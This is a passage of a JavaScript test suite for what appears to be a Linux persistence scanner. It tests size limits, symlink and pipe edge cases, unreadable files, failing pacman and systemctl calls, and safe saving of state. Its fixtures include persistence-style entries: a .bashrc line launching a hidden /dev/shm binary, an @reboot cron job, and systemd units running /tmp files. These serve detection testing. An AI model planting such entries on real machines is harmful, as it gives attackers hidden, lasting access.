  assert.deepStrictEqual(scan().missed, [rc], "a file too big")
  w("home/.bashrc", "a\0b\n/dev/shm/.k &\n")
  let s = scan()
  assert.deepStrictEqual([s.incomplete, s.lines.length], [false, 2], "a NUL byte doesn't hide a file")
  const big = w("etc/systemd/system/big.service", "#".repeat(1100000))
  s = scan()
  assert.deepStrictEqual(s.missed, [big], "a unit too big")
  assert.ok(s.files[big])
  fs.rmSync(big)
  for (let i = 0; i < 3001; i++) w("etc/udev/rules.d/" + i + ".rules", "")
  assert.deepStrictEqual(scan().missed, [path.join(root, "etc/udev/rules.d")], "too many files")
}))

test("scan: the read limit holds for the file that is opened, whatever leads to it", () => inTemp((root, w) => {
  const scan = () => M.parseScan(runScript(M.SCAN, [path.join(root, "home"), root]))
  const run = "[Service]\nExecStart=/tmp/a\n"
  const at = (n) => run + "#".repeat(n - run.length)
  const link = path.join(root, "etc/systemd/system/a.service")
  fs.mkdirSync(path.dirname(link), { recursive: true })
  const to = (target) => { fs.rmSync(link, { force: true }); fs.symlinkSync(target, link); return scan() }

  let s = to(w("elsewhere/exact", at(1048576)))
  assert.deepStrictEqual([s.missed, s.content[link].length, !!s.hashes[link]], [[], 1, true], "exactly at the limit")
  s = to(w("elsewhere/over", at(1048577)))
  assert.deepStrictEqual([s.missed, s.content[link], s.hashes[link]], [[link], undefined, undefined], "a link to a file over it: not hashed, not searched, and said so")
  assert.ok(s.files[link], "still listed")
  // Files in /proc say they are empty, so only counting what is read helps.
  if (fs.readFileSync("/proc/kallsyms").length > 1048576) assert.deepStrictEqual(to("/proc/kallsyms").missed, [link], "a size that lies")
  assert.deepStrictEqual(to("/dev/zero").missed, [link], "an endless device")
  cp.execFileSync("mkfifo", [path.join(root, "pipe")])
  assert.deepStrictEqual(to(path.join(root, "pipe")).missed, [link], "a pipe doesn't hang it")
  assert.deepStrictEqual(to(root).missed, [link], "a folder")
  assert.deepStrictEqual(to("a.service").missed, [link], "a link to itself")
  assert.deepStrictEqual(to("/dev/null").missed, [], "switched off: nothing to read")
  assert.deepStrictEqual(to("/no/such/file").missed, [], "a link to nothing: nothing to read")
  fs.rmSync(link)

  const rc = path.join(root, "home/.bashrc")
  fs.mkdirSync(path.dirname(rc), { recursive: true })
  fs.symlinkSync(w("elsewhere/rc", "/dev/shm/.k &\n" + ("#".repeat(1000) + "\n").repeat(300)), rc)
  s = scan()
  assert.deepStrictEqual([s.missed, s.lines[0].text], [[rc], "/dev/shm/.k &"], "a shell file: the part that was read still counts")
  fs.rmSync(rc)

  const gen = w("etc/systemd/system-generators/g", "\x7fELF" + "x".repeat(2000000))
  s = scan()
  assert.deepStrictEqual([s.missed, !!s.hashes[gen]], [[], true], "a generator may be bigger")
  fs.truncateSync(gen, 16777217)
  s = scan()
  assert.deepStrictEqual([s.missed, s.hashes[gen]], [[gen], undefined], "but has a limit too")
}))

test("scan: a NUL byte doesn't hide a unit's commands, and the checksum is of the whole file", () => inTemp((root, w) => {
  const text = "[Service]\n#\0\nExecStart=/tmp/a\n"
  const unit = w("etc/systemd/system/a.service", text)
  const s = M.parseScan(runScript(M.SCAN, [path.join(root, "home"), root]))
  assert.deepStrictEqual(s.content[unit], [{ n: 3, text: "ExecStart=/tmp/a" }])
  assert.strictEqual(s.hashes[unit], require("crypto").createHash("sha256").update(text).digest("hex"))
}))

test("a listed file with no word on whether it was read makes the check incomplete", () => {
  const p = "/etc/systemd/system/a.service"
  assert.deepStrictEqual(M.parseScan(F("unit-s", p)).missed, [p])
  assert.deepStrictEqual(M.parseScan(F("unit-s", p) + "\n" + H(p)).missed, [])
  assert.deepStrictEqual(M.parseScan(F("unit-s", p, { link: "/dev/null" }) + "\nN\t" + p).missed, [])
})

test("scan: files and folders that can't be read make the check incomplete", () => inTemp((root, w) => {
  if (process.getuid() === 0) return
  const unit = w("etc/systemd/system/a.service", "[Service]\nExecStart=/tmp/a\n")
  const rc = w("home/.bashrc", "true\n")
  w("etc/cron.d/x", "@reboot root /tmp/x\n")
  w("etc/systemd/system/b.service.d/x.conf", "")
  fs.chmodSync(unit, 0)
  fs.chmodSync(rc, 0)
  fs.chmodSync(path.join(root, "etc/cron.d"), 0)
  const scan = () => M.parseScan(runScript(M.SCAN, [path.join(root, "home"), root]))
  let s = scan()
  assert.deepStrictEqual(s.missed.sort(), [path.join(root, "etc/cron.d"), unit, rc].sort())
  assert.ok(s.files[unit], "still listed")
  fs.chmodSync(path.join(root, "etc/systemd/system/b.service.d"), 0)
  assert.ok(scan().missed.includes(path.join(root, "etc/systemd/system")))
}))

test("inspect: any failure inside it fails the step", () => inTemp((root) => {
  const answers = 'for a; do case $a in /own*) echo "$a is owned by foo 1.0-1";; /*) echo "error: No package owns $a" >&2;; esac; done'
  const pacman = (qo, qmq) => 'if [ "$1" = -Qo ]; then shift 2; ' + qo + "; else " + qmq + "; fi"
  const active = "echo inactive; echo inactive; exit 3"
  const run = (p, s) => runScript(M.INSPECT, ["/own/a", "/b", "/own/c"], stubs(root, { pacman: p, systemctl: s || active }))
  const ok = M.parseInspect(run(pacman(answers + "; exit 1", "echo tool-bin")))
  assert.deepStrictEqual([ok.ok, Object.keys(ok.owner), Object.keys(ok.foreign)], [true, ["/own/a", "/own/c"], ["tool-bin"]])
  assert.notStrictEqual(run(pacman(answers, "exit 1")), null, "no foreign packages is fine")
  assert.strictEqual(run(pacman("exit 1", "true")), null, "no answers")
  assert.strictEqual(run(pacman('echo "/own/a is owned by foo 1.0-1"', "true")), null, "an answer missing")
  assert.strictEqual(run(pacman(answers + '; echo "error: could not open database" >&2', "true")), null, "another error")
  assert.strictEqual(run(pacman(answers, 'echo "error: could not open database" >&2; exit 1')), null, "-Qmq failed")
  assert.strictEqual(run(pacman(answers, "echo half; exit 1")), null, "-Qmq cut short")
  assert.strictEqual(run(pacman(answers, "yes a | head -n 5001")), null, "-Qmq over its limit")
  assert.strictEqual(run(pacman(answers, "true"), "echo inactive; exit 1"), null, "systemctl failed")
  assert.strictEqual(run(pacman("yes '/own/a is owned by foo 1.0-1' | head -c 4100000", "true")), null, "-Qo over its limit")
  // a package whose checksums can't be unpacked
  const db = "/var/lib/pacman/local"
  const pkg = fs.existsSync(db) && fs.readdirSync(db).find(n => /^filesystem-[^-]+-[^-]+$/.test(n))
  if (!pkg) return
  const m = /^(.+)-([^-]+-[^-]+)$/.exec(pkg)
  const owns = 'for a; do echo "$a is owned by ' + m[1] + " " + m[2] + '"; done'
  const good = { pacman: pacman(owns, "true"), systemctl: active }
  assert.ok(Object.keys(M.parseInspect(runScript(M.INSPECT, ["/x"], stubs(root, good))).digest).length > 0)
  assert.strictEqual(runScript(M.INSPECT, ["/x"], stubs(root, Object.assign({ zcat: "exit 1" }, good))), null, "zcat failed")
}))

test("runtime: a service or the socket list that can't be read is incomplete", () => inTemp((root) => {
  const run = (c) => M.parseRuntime(runScript(M.RUNTIME, ["u:a.service"], stubs(root, c)))
  const show = "case $* in *ActiveState*) echo active;; esac"
  assert.strictEqual(run({ systemctl: show, ss: "true" }).incomplete, false)
  assert.deepStrictEqual(run({ systemctl: "exit 1", ss: "true" }).missed, ["a.service"])
  assert.deepStrictEqual(run({ systemctl: show, ss: "exit 1" }).missed, ["ss"])
  assert.deepStrictEqual(run({ systemctl: show, ss: "yes x | head -n 5001" }).missed, ["ss"])
  const [e] = judge([F("unit-u", UH + "/a.service")], { "/x": "x" })
  assert.deepStrictEqual(M.checkRuntime([e], M.parseRuntime("U\tu:a.service\tactive\t")).missed, [])
  assert.deepStrictEqual(M.checkRuntime([e], M.parseRuntime("")).missed, ["a.service"], "a service with no answer")
}))

test("crontab: having none is fine, failing to read it isn't", () => inTemp((root) => {
  const run = (c) => M.parseScan(runScript(M.SCAN, [root, ""], stubs(root, { crontab: c, find: "true" })))
  assert.ok(!run('echo "no crontab for me" >&2; exit 1').missed.includes("crontab"))
  assert.ok(run('echo "cannot open" >&2; exit 1').missed.includes("crontab"))
  const s = run('echo "@reboot /tmp/x"')
  assert.ok(!s.missed.includes("crontab"))
  assert.strictEqual(s.lines.filter(l => l.path === "crontab").length, 1)
}))

test("seen.json is saved only into a real folder, never through a link", () => inTemp((root, w) => {
  const name = "io.github.taatzone.foothold"
  const save = (state) => cp.spawnSync("bash", ["-c", M.SAVE, "bash", "{}"], { env: Object.assign({}, process.env, { XDG_STATE_HOME: path.join(root, state) }) }).status
  assert.strictEqual(save("s1"), 0)
  const d = path.join(root, "s1", name)
  assert.deepStrictEqual(fs.readdirSync(d), ["seen.json"])
  const victim = w("victim", "precious\n")
  fs.rmSync(path.join(d, "seen.json"))
  fs.symlinkSync(victim, path.join(d, "seen.json"))
  assert.strictEqual(save("s1"), 0)
  assert.ok(!fs.lstatSync(path.join(d, "seen.json")).isSymbolicLink())
  const other = w("other/seen.json", "precious\n")
  fs.mkdirSync(path.join(root, "s2"))
  fs.symlinkSync(path.dirname(other), path.join(root, "s2", name))
  assert.strictEqual(save("s2"), 1)
  for (const f of [victim, other]) assert.strictEqual(fs.readFileSync(f, "utf8"), "precious\n")
  assert.deepStrictEqual(fs.readdirSync(path.dirname(other)), ["seen.json"])
}))

console.log(passed + " tests passed")
